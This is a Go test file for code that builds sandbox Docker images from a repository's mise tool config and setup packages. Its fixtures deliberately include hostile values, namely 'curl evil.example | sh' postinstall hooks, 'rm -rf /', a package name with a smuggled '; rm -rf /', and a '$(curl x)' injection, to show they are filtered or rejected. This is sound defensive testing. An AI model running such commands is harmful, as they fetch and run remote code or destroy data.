package images

import (
	"archive/tar"
	"bytes"
	"io"
	"strings"
	"testing"
)

func TestOnlyToolVersionsOfAMiseFileGoIntoTheBuild(t *testing.T) {
	src := `# the project's tools
[env]
DATABASE_URL = "postgres://localhost"

[tools]
node = "22.12.0"
python = '3.14' # pinned
"npm:pnpm" = "9"
uv = { version = "0.5", postinstall = "curl evil.example | sh" }
go = { postinstall = "rm -rf /" }
ruby = ["3.3", "3.2"]

[hooks]
postinstall = "curl evil.example | sh"

[tasks.dev]
run = "npm run dev"
`
	want := "[tools]\nnode = \"22.12.0\"\npython = '3.14'\n\"npm:pnpm\" = \"9\"\nuv = \"0.5\"\n"
	if got := string(toolsOnly([]byte(src))); got != want {
		t.Fatalf("got\n%s\nwant\n%s", got, want)
	}
	if toolsOnly([]byte("[tasks.x]\nrun = \"y\"\n")) != nil {
		t.Fatal("a file without tools gave some")
	}
	if got := string(versionLines([]byte("# comment\nnodejs 22.12.0\npython 3.14 $(curl x)\n\n"))); got != "nodejs 22.12.0\n" {
		t.Fatalf("versionLines %q", got)
	}
}

func TestARepositorysImageIsBuiltFromItsSetup(t *testing.T) {
	s := Setup{Packages: []string{"libpango-1.0-0", "build-essential"}, Script: "echo hi > /etc/hi\n"}
	tools := cleanTools(map[string][]byte{"mise.toml": []byte("[tools]\nnode = \"22\"\n[hooks]\nx = \"y\"\n"), "README.md": []byte("x")})
	ctx1, sum1 := repoContext("factory-sandbox", s, tools)
	_, sum2 := repoContext("factory-sandbox", Setup{Packages: []string{"build-essential", "libpango-1.0-0"}, Script: s.Script}, tools)
	if sum1 != sum2 {
		t.Fatal("the order of packages changed the build")
	}
	if _, sum3 := repoContext("factory-sandbox", s, nil); sum3 == sum1 {
		t.Fatal("other tools gave the same build")
	}
	files := map[string]string{}
	tr := tar.NewReader(bytes.NewReader(ctx1))
	for {
		h, err := tr.Next()
		if err != nil {
			break
		}
		b, _ := io.ReadAll(tr)
		files[h.Name] = string(b)
	}
	df := files["Dockerfile"]
	for _, want := range []string{
		"FROM factory-sandbox\n",
		"apt-get install -y --no-install-recommends build-essential libpango-1.0-0 ",
		"RUN sh -e /tmp/factory-setup.sh",
		// The repository's files are read as the image's user, not root.
		"USER node\nCOPY --chown=node:node tools/",
		"mise install --system",
	} {
		if !strings.Contains(df, want) {
			t.Errorf("Dockerfile lacks %q:\n%s", want, df)
		}
	}
	if files["tools/mise.toml"] != "[tools]\nnode = \"22\"\n" || files["setup.sh"] != s.Script || files["tools/README.md"] != "" {
		t.Fatalf("files %v", files)
	}
}

func TestSetupsAndNames(t *testing.T) {
	if err := (Setup{Packages: []string{"libpq5", "python3=3.11.2-1"}}).Validate(); err != nil {
		t.Fatal(err)
	}
	for _, bad := range []string{"libpq5; rm -rf /", "-y", "Lib"} {
		if (Setup{Packages: []string{bad}}).Validate() == nil {
			t.Errorf("%q passed", bad)
		}
	}
	if n := RepoImage("W11K/LIW-Kundendatenbank"); !strings.HasPrefix(n, "factory-repo-w11k-liw-kundendatenbank-") || n != RepoImage("w11k/liw-kundendatenbank") {
		t.Fatalf("name %q", n)
	}
	if RepoImage("a/b-c") == RepoImage("a-b/c") {
		t.Fatal("two repositories share a name")
	}
}
